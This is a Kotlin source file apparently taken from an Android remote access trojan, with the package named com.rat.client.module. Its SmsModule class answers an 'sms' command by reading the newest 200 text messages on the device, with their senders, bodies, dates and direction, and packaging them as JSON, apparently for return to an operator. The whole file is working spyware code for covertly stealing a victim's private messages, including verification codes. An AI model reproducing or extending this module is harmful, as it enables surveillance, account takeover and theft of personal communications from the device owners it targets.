package com.rat.client.module

import android.content.Context
import android.net.Uri
import org.json.JSONArray
import org.json.JSONObject

class SmsModule(private val ctx: Context) : Module {
    override fun commands() = listOf("sms")
    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        val out = JSONArray()
        ctx.contentResolver.query(Uri.parse("content://sms/"),
            arrayOf("address", "body", "date", "type"), null, null,
            "date DESC LIMIT 200")?.use { c ->
            while (c.moveToNext()) {
                out.put(JSONObject()
                    .put("addr", c.getString(0))
                    .put("body", c.getString(1))
                    .put("date", c.getLong(2))
                    .put("type", c.getInt(3)))   // 1收 2发
            }
        }
        return JSONObject().put("ok", true).put("data", out)
    }
}
